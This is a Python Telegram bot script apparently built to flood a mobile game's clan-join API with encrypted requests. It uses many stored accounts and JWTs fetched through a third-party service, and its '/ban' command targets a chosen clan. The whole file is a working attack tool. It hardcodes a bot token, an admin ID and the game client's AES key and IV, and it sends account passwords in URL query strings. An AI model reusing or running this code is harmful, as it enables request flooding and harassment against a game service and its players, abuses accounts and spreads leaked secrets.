import json
import requests
import time
import threading
import asyncio
from telebot import TeleBot, types
from reqClan_pb2 import MyMessage
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta
import os
from queue import Queue
import multiprocessing

#Codex-Top1

BOT_TOKEN = "7983486051:AAGQT-mC1Z64R7uXjY79jDmu2L7iGYjK53I"  # Replace with your bot token
ADMIN_IDS = [6007076792]  

bot = TeleBot(BOT_TOKEN, threaded=True)

ACCOUNTS_FILE = 'accs.txt'
JWT_FILE = 'jwt.json'

KEY = bytes([89,103,38,116,99,37,68,69,117,104,54,37,90,99,94,56])
IV = bytes([54,111,121,90,68,114,50,50,69,51,121,99,104,106,77,37])

# URLs
JWT_URL = "https://jwt-tmk.vercel.app/GeneRate-Jwt"
CLAN_URL = "https://clientbp.ggblueshark.com/RequestJoinClan"

CPU_CORES = 25  
MAX_WORKERS = CPU_CORES * 100  
REQUESTS_PER_THREAD = 50
JWT_REFRESH_HOURS = 8

accounts = {}
jwt_data = {}
attack_stats = {
    'total_requests': 0,
    'successful': 0,
    'failed': 0,
    'active': False,
    'start_time': None,
    'rps': 0  # Requests per second
}
jwt_refresh_thread = None
stop_refresh = False

def load_accounts():
    """Load accounts from accs.txt"""
    global accounts
    try:
        with open(ACCOUNTS_FILE, 'r') as f:
            accounts = json.load(f)
        print(f"✅ Loaded {len(accounts)} accounts")
        return True
    except Exception as e:
        print(f"❌ Error loading accounts: {e}")
        return False
#Codex-Top1
def load_jwt_file():
    """Load JWT tokens from jwt.json"""
    global jwt_data
    if os.path.exists(JWT_FILE):
        try:
            with open(JWT_FILE, 'r') as f:
                jwt_data = json.load(f)
            print(f"✅ Loaded {len(jwt_data)} JWT tokens from file")
            
            # Validate tokens are not expired
            valid_count = 0
            for uid, data in list(jwt_data.items()):
                if is_token_valid(data):
                    valid_count += 1
                else:
                    del jwt_data[uid]
            
            print(f"✅ {valid_count} valid tokens, {len(jwt_data) - valid_count} expired")
            return True
        except Exception as e:
            print(f"❌ Error loading JWT file: {e}")
            jwt_data = {}
    else:
        print("⚠️  jwt.json not found, will create new one")
        jwt_data = {}
    return False

def save_jwt_file():
    """Save JWT tokens to jwt.json"""
    try:
        with open(JWT_FILE, 'w') as f:
            json.dump(jwt_data, f, indent=2)
        return True
    except Exception as e:
        print(f"❌ Error saving JWT file: {e}")
        return False

def is_token_valid(token_data):
    """Check if token is still valid (not expired)"""
    if 'timestamp' not in token_data:
        return False
    
    token_time = datetime.fromisoformat(token_data['timestamp'])
    current_time = datetime.now()
    age = current_time - token_time
    
    return age.total_seconds() < (JWT_REFRESH_HOURS * 3600)


def get_jwt_token_single(uid, password):
    """Get JWT token for single account"""
    try:
        response = requests.get(
            f"{JWT_URL}?uid={uid}&password={password}",
            timeout=15
        )
        if response.status_code == 200:
            token = response.text.strip()
            return {
                'token': token,
                'timestamp': datetime.now().isoformat(),
                'uid': uid
            }
    except Exception as e:
        print(f"❌ JWT error for {uid}: {e}")
    return None
#Codex-Top1
def refresh_all_jwt_tokens(progress_callback=None):
    """Refresh all JWT tokens with extreme speed"""
    global jwt_data
    print("\n" + "="*50)
    print("🔄 STARTING JWT TOKEN REFRESH")
    print("="*50)
    
    start_time = time.time()
    successful = 0
    failed = 0
    
    # Use ThreadPoolExecutor for parallel requests
    with ThreadPoolExecutor(max_workers=50) as executor:
        future_to_uid = {
            executor.submit(get_jwt_token_single, uid, pwd): uid 
            for uid, pwd in accounts.items()
        }
        
        total = len(future_to_uid)
        completed = 0
        
        for future in as_completed(future_to_uid):
            uid = future_to_uid[future]
            completed += 1
            
            try:
                result = future.result()
                if result:
                    jwt_data[uid] = result
                    successful += 1
                    print(f"✅ [{completed}/{total}] JWT loaded for {uid}")
                else:
                    failed += 1
                    print(f"❌ [{completed}/{total}] Failed for {uid}")
                
                if progress_callback:
                    progress_callback(completed, total, successful)
                    
            except Exception as e:
                failed += 1
                print(f"❌ [{completed}/{total}] Exception for {uid}: {e}")
    
    # Save to file
    save_jwt_file()
    
    elapsed = time.time() - start_time
    print("\n" + "="*50)
    print(f"✅ JWT REFRESH COMPLETED in {elapsed:.2f}s")
    print(f"✅ Successful: {successful}/{total}")
    print(f"❌ Failed: {failed}/{total}")
    print("="*50 + "\n")
    
    return successful, failed
#Codex-Top1
def auto_refresh_jwt_worker():
    """Background worker to auto-refresh JWT tokens every 8 hours"""
    global stop_refresh
    
    while not stop_refresh:
        print(f"\n⏰ Next JWT refresh in {JWT_REFRESH_HOURS} hours...")
        
        # Wait for 8 hours (check every minute if we should stop)
        for _ in range(JWT_REFRESH_HOURS * 60):
            if stop_refresh:
                return
            time.sleep(60)
        
        if not stop_refresh:
            print("\n🔄 Auto-refreshing JWT tokens...")
            refresh_all_jwt_tokens()
#Codex-Top1
def start_jwt_auto_refresh():
    """Start automatic JWT refresh thread"""
    global jwt_refresh_thread, stop_refresh
    stop_refresh = False
    
    jwt_refresh_thread = threading.Thread(target=auto_refresh_jwt_worker, daemon=True)
    jwt_refresh_thread.start()
    print("✅ JWT auto-refresh started (every 8 hours)")


#Codex-Top1
class AttackWorker:
    """High-performance attack worker"""
    
    def __init__(self, uid, jwt_token, clan_id):
        self.uid = uid
        self.jwt_token = jwt_token
        self.clan_id = clan_id
        self.session = requests.Session()
        
    def create_encrypted_payload(self):
        """Create encrypted payload"""
        message = MyMessage()
        message.field_1 = int(self.clan_id)
        serialized_data = message.SerializeToString()
        
        cipher = AES.new(KEY, AES.MODE_CBC, IV)
        encrypted_data = cipher.encrypt(pad(serialized_data, AES.block_size))
        return encrypted_data
#Codex-Top1    
    def send_single_request(self):
        """Send single optimized request"""
        try:
            encrypted_data = self.create_encrypted_payload()
            
            headers = {
                'User-Agent': "Dalvik/2.1.0 (Linux; U; Android 10; m3 note Build/QD4A.200805.003)",
                'Connection': "Keep-Alive",
                'Accept-Encoding': "gzip",
                'Content-Type': "application/octet-stream",
                'Authorization': f"Bearer {self.jwt_token}",
                'X-Unity-Version': "2018.4.11f1",
                'X-GA': "v1 1",
                'ReleaseVersion': "OB50",
            }
            
            response = self.session.post(
                CLAN_URL, 
                data=encrypted_data, 
                headers=headers,
                timeout=3
            )
            
            return response.status_code == 200
            
        except:
            return False
    
    def attack_burst(self, num_requests):
        """Send burst of requests"""
        success = 0
        for _ in range(num_requests):
            if not attack_stats['active']:
                break
            
            if self.send_single_request():
                success += 1
                attack_stats['successful'] += 1
            else:
                attack_stats['failed'] += 1
            
            attack_stats['total_requests'] += 1
        
        return success

def calculate_rps():
    """Calculate requests per second"""
    if attack_stats['start_time']:
        elapsed = time.time() - attack_stats['start_time']
        if elapsed > 0:
            attack_stats['rps'] = attack_stats['total_requests'] / elapsed
#Codex-Top1
def ultra_speed_attack(clan_id, requests_per_token):
    """Ultra high-speed attack using all available tokens"""
    global attack_stats
    
    if not jwt_data:
        return False, "No JWT tokens available!"
    
    # Reset stats
    attack_stats = {
        'total_requests': 0,
        'successful': 0,
        'failed': 0,
        'active': True,
        'start_time': time.time(),
        'rps': 0
    }
    
    print("\n" + "="*60)
    print("⚔️  ULTRA SPEED ATTACK INITIATED")
    print("="*60)
    print(f"🎯 Target Clan: {clan_id}")
    print(f"🔑 Active Tokens: {len(jwt_data)}")
    print(f"📊 Requests per Token: {requests_per_token}")
    print(f"💻 Max Workers: {MAX_WORKERS}")
    print(f"📈 Expected Total: {len(jwt_data) * requests_per_token:,}")
    print("="*60 + "\n")
    
    # Create workers for each token
    workers = []
    for uid, data in jwt_data.items():
        if 'token' in data:
            worker = AttackWorker(uid, data['token'], clan_id)
            workers.append((worker, requests_per_token))
    
    # Execute attack with massive parallelism
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        futures = [
            executor.submit(worker.attack_burst, num_req)
            for worker, num_req in workers
        ]
        
        # Monitor progress
        completed = 0
        for future in as_completed(futures):
            completed += 1
            calculate_rps()
            
            if completed % 10 == 0:
                print(f"⚡ Progress: {completed}/{len(futures)} | "
                      f"Total: {attack_stats['total_requests']:,} | "
                      f"Success: {attack_stats['successful']:,} | "
                      f"RPS: {attack_stats['rps']:.0f}")
    
    attack_stats['active'] = False
    calculate_rps()
    
    print("\n" + "="*60)
    print("✅ ATTACK COMPLETED")
    print("="*60)
    print(f"📊 Total Requests: {attack_stats['total_requests']:,}")
    print(f"✅ Successful: {attack_stats['successful']:,}")
    print(f"❌ Failed: {attack_stats['failed']:,}")
    print(f"⚡ Average RPS: {attack_stats['rps']:.0f}")
    print("="*60 + "\n")  
    return True, "Attack completed successfully!"


def is_admin(user_id):
    return user_id in ADMIN_IDS

def admin_only(func):
    def wrapper(message):
        if not is_admin(message.from_user.id):
            bot.reply_to(message, "❌ **NON Admin**\n\nadmin: @codexphpx")
            return
        return func(message)
    return wrapper

def create_main_keyboard():
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    btn1 = types.KeyboardButton("⚔️ Attack")
    btn2 = types.KeyboardButton("📊 Stats")
    btn3 = types.KeyboardButton("🔄 Refresh JWT")
    btn4 = types.KeyboardButton("ℹ️ System Info")
    markup.add(btn1, btn2, btn3, btn4)
    return markup

def format_stats():
    status = "🟢 **ACTIVE**" if attack_stats['active'] else "🔴 **IDLE**"
    
    # Calculate uptime if attack is running
    uptime = ""
    if attack_stats['start_time'] and attack_stats['active']:
        elapsed = time.time() - attack_stats['start_time']
        uptime = f"\n**⏱️ Runtime:** `{elapsed:.1f}s`"
    
    return f"""
╔══════════════════════════════╗
║      📊 **ATTACK STATISTICS**      ║
╚══════════════════════════════╝

**Status:** {status}{uptime}

**📈 Total Requests:** `{attack_stats['total_requests']:,}`
**✅ Successful:** `{attack_stats['successful']:,}`
**❌ Failed:** `{attack_stats['failed']:,}`
**⚡ Speed:** `{attack_stats['rps']:.0f} req/s`
**👥 Accounts:** `{len(accounts)}`
**💻 Max Workers:** `{MAX_WORKERS}`

━━━━━━━━━━━━━━━━━━━━━━━━━━━
#Codex-Top1
"""



@bot.message_handler(commands=['start'])
@admin_only
def start_command(message):
    welcome_text = f"""
╔══════════════════════════════╗
║    ⚔️ **ULTRA ATTACK BOT** ⚔️     ║
╚══════════════════════════════╝

**🚀 Ultra High-Speed Attack System**

**⚡ Performance:**
• CPU Cores: `{CPU_CORES}`
• Max Workers: `{MAX_WORKERS}`

**🎯 Commands:**
• `/ban <clan_id> <1000>` 
• `/stop` - Stop attack

**📌 Quick Start:**
`/ban 3086674226 1000`

━━━━━━━━━━━━━━━━━━━━━━━━━━━
"""
    bot.send_message(
        message.chat.id,
        welcome_text,
        reply_markup=create_main_keyboard(),
        parse_mode='Markdown'
    )

@bot.message_handler(commands=['ban'])
@admin_only
def ban_command(message):
    try:
        parts = message.text.split()
        if len(parts) < 2:
            bot.reply_to(
                message,
                "❌ **Usage:** `/ban <clan_id> <requests_per_token>`\n\n"
                "**Example:** `/ban 3086674226 2000`"
            )
            return
        
        clan_id = parts[1]
        requests_per_token = int(parts[2]) if len(parts) > 2 else 1000
        
        if attack_stats['active']:
            bot.reply_to(message, "⚠️ **Attack in progress!** Use `/stop` first.")
            return
        
        # Check JWT tokens
        if not jwt_data:
            bot.reply_to(message, "⚠️ **No JWT tokens!** Use `/refresh` first.")
            return
        
        # Verify tokens are valid
        valid_tokens = sum(1 for data in jwt_data.values() if is_token_valid(data))
        if valid_tokens == 0:
            bot.reply_to(message, "⚠️ **All tokens expired!** Use `/refresh` first.")
            return
        
        total_requests = len(jwt_data) * requests_per_token
        
        attack_msg = bot.reply_to(
            message,
            f"""
╔══════════════════════════════╗
║     ⚔️ **ATTACK LAUNCHED** ⚔️      ║
╚══════════════════════════════╝
**🎯 Target:** `{clan_id}`
**📊 Requests/Token:** `{requests_per_token:,}`
**📈 Total Requests:** `{total_requests:,}`
**💻 Workers:** `{MAX_WORKERS}`
**⚡ Expected RPS:** `{MAX_WORKERS * 2}`+
━━━━━━━━━━━━━━━━━━━━━━━━━━━
**🚀 Initializing attack...**
""",
            parse_mode='Markdown'
        )
        
        def run_attack():
            time.sleep(1)
            
            # Update message
            try:
                bot.edit_message_text(
                    f"""
╔══════════════════════════════╗
║   ⚔️ **ATTACK IN PROGRESS** ⚔️    ║
╚══════════════════════════════╝
**🎯 Target:** `{clan_id}`
━━━━━━━━━━━━━━━━━━━━━━━━━━━
**💥 ATTACKING...**
""",
                    attack_msg.chat.id,
                    attack_msg.message_id,
                    parse_mode='Markdown'
                )
            except:
                pass
            
            # Monitor thread
            def monitor():
                last_update = 0
                while attack_stats['active']:
                    time.sleep(2)
                    if time.time() - last_update > 3:
                        try:
                            bot.edit_message_text(
                                f"""
╔══════════════════════════════╗
║   ⚔️ **ATTACK IN PROGRESS** ⚔️    ║
╚══════════════════════════════╝
**🎯 Target:** `{clan_id}`
**📊 Progress:** `{attack_stats['total_requests']:,}/{total_requests:,}`
**✅ Success:** `{attack_stats['successful']:,}`
**❌ Failed:** `{attack_stats['failed']:,}`
**⚡ Speed:** `{attack_stats['rps']:.0f} req/s`
#Codex-Top1
━━━━━━━━━━━━━━━━━━━━━━━━━━━
**💥 FULL POWER!**
""",
                                attack_msg.chat.id,
                                attack_msg.message_id,
                                parse_mode='Markdown'
                            )
                            last_update = time.time()
                        except:
                            pass
            
            monitor_thread = threading.Thread(target=monitor, daemon=True)
            monitor_thread.start()
            
            # Execute attack
            success, msg = ultra_speed_attack(clan_id, requests_per_token)
            
            # Final message
            success_rate = (attack_stats['successful'] / attack_stats['total_requests'] * 100) if attack_stats['total_requests'] > 0 else 0
            
            bot.edit_message_text(
                f"""
╔══════════════════════════════╗
║    ✅ **ATTACK COMPLETED** ✅     ║
╚══════════════════════════════╝
**🎯 Target:** `{clan_id}`
**📊 Final Results:**
**Total Sent:** `{attack_stats['total_requests']:,}`
**✅ Successful:** `{attack_stats['failed']:,}`
**📈 Success Rate:** `{success_rate:.1f}%`
**⚡ Average Speed:** `{attack_stats['rps']:.0f} req/s`
#Codex-Top1
━━━━━━━━━━━━━━━━━━━━━━━━━━━
**🎉 MISSION ACCOMPLISHED!**
""",
                attack_msg.chat.id,
                attack_msg.message_id,
                parse_mode='Markdown'
            )
        
        threading.Thread(target=run_attack, daemon=True).start()
        
    except Exception as e:
        bot.reply_to(message, f"❌ **Error:** `{str(e)}`", parse_mode='Markdown')

@bot.message_handler(commands=['refresh'])
@admin_only
def refresh_command(message):
    refresh_msg = bot.reply_to(message, "🔄 **Refreshing JWT tokens...**\n\nPlease wait...")
    
    def update_progress(completed, total, successful):
        try:
            progress = int(completed / total * 100)
            bot.edit_message_text(
                f"🔄 **Refreshing JWT tokens...**\n\n"
                f"Progress: `{completed}/{total}` ({progress}%)\n"
                f"✅ Successful: `{successful}`",
                refresh_msg.chat.id,
                refresh_msg.message_id,
                parse_mode='Markdown'
            )
        except:
            pass
    
    def do_refresh():
        successful, failed = refresh_all_jwt_tokens(update_progress)
        
        bot.edit_message_text(
            f"""
╔══════════════════════════════╗
║    ✅ **JWT TOKENS LOADED** ✅     ║
╚══════════════════════════════╝

**✅ Successful:** `{successful}`
**❌ Failed:** `{failed}`
━━━━━━━━━━━━━━━━━━━━━━━━━━━
**⚔️ Ready for attack!** #Codex-Top1
""",
            refresh_msg.chat.id,
            refresh_msg.message_id,
            parse_mode='Markdown'
        )
    
    threading.Thread(target=do_refresh, daemon=True).start()

@bot.message_handler(commands=['stats'])
@admin_only
def stats_command(message):
    bot.send_message(message.chat.id, format_stats(), parse_mode='Markdown')

@bot.message_handler(commands=['stop'])
@admin_only
def stop_command(message):
    if not attack_stats['active']:
        bot.reply_to(message, "ℹ️ No active attack.")
        return
    
    attack_stats['active'] = False
    bot.reply_to(message, "🛑 **Attack stopped!**\n\nTerminating threads...", parse_mode='Markdown')

# Button handlers
@bot.message_handler(func=lambda m: m.text == "⚔️ Attack")
@admin_only
def button_attack(message):
    bot.send_message(
        message.chat.id,
        "**🎯 Launch Attack**\n\n"
        "Usage: `/ban <clan_id> <requests>`\n\n"
        "Example:\n`/ban 3086674226 2000`",
        parse_mode='Markdown'
    )

@bot.message_handler(func=lambda m: m.text == "📊 Stats")
@admin_only
def button_stats(message):
    stats_command(message)

@bot.message_handler(func=lambda m: m.text == "🔄 Refresh JWT")
@admin_only
def button_refresh(message):
    refresh_command(message)

@bot.message_handler(func=lambda m: m.text == "ℹ️ System Info")
@admin_only
def button_info(message):
    # Check JWT file age
    jwt_age = "N/A"
    if os.path.exists(JWT_FILE):
        jwt_time = datetime.fromtimestamp(os.path.getmtime(JWT_FILE))
        age = datetime.now() - jwt_time
        hours = age.total_seconds() / 3600
        jwt_age = f"{hours:.1f}h ago"
    
    info_text = f"""
╔══════════════════════════════╗
║       ℹ️ **SYSTEM INFO** ℹ️        ║
╚══════════════════════════════╝
**⚡ Performance:**
• CPU Cores: `{CPU_CORES}`
• Max Workers: `{MAX_WORKERS}`
• Requests/Thread: `{REQUESTS_PER_THREAD}`
**📊 Status:**
• Accounts: `{len(accounts)}`
━━━━━━━━━━━━━━━━━━━━━━━━━━━
**⚔️ admin @cpdexphpx**
"""
    bot.send_message(message.chat.id, info_text, parse_mode='Markdown')

def initialize_system():
    """Initialize the attack system"""
    print("\n" + "="*60)
    print("⚔️  ULTRA SPEED ATTACK SYSTEM INITIALIZING")
    print("="*60)
    
    # Load accounts
    print("\n📁 Loading accounts...")
    if not load_accounts():
        print("❌ Failed to load accounts!")
        return False
    
    # Load JWT tokens from file
    print("\n🔑 Loading JWT tokens from file...")
    load_jwt_file()
    
    # Check if we need to refresh
    valid_tokens = sum(1 for data in jwt_data.values() if is_token_valid(data))
    
    if valid_tokens < len(accounts) * 0.8:  # If less than 80% valid
        print(f"\n⚠️  Only {valid_tokens}/{len(accounts)} valid tokens")
        print("🔄 Refreshing all JWT tokens...")
        refresh_all_jwt_tokens()
    else:
        print(f"✅ {valid_tokens}/{len(accounts)} tokens are valid")
    
    # Start auto-refresh thread
    print("\n⏰ Starting JWT auto-refresh (every 8 hours)...")
    start_jwt_auto_refresh()
    
    print("\n" + "="*60)
    print("✅ SYSTEM READY")
    print("="*60)
    print(f"👥 Accounts: {len(accounts)}")
    print(f"🔑 JWT Tokens: {len(jwt_data)}")
    print(f"💻 Max Workers: {MAX_WORKERS}")
    print(f"⚡ Expected Peak RPS: {MAX_WORKERS * 3}+")
    print("="*60 + "\n")
    
    return True

if __name__ == "__main__":
    # Initialize system
    if not initialize_system():
        print("❌ System initialization failed!")
        exit(1)
    
    # Start bot
    print("🤖 Starting Telegram bot...\n")
    print("="*60)
    print("✅ BOT IS NOW RUNNING")
    print("="*60)
    print("Waiting for commands...\n")
    
    try:
        bot.infinity_polling()
    except KeyboardInterrupt:
        print("\n\n🛑 Shutting down...")
        stop_refresh = True
        print("✅ Goodbye!")
        #Codex-Top1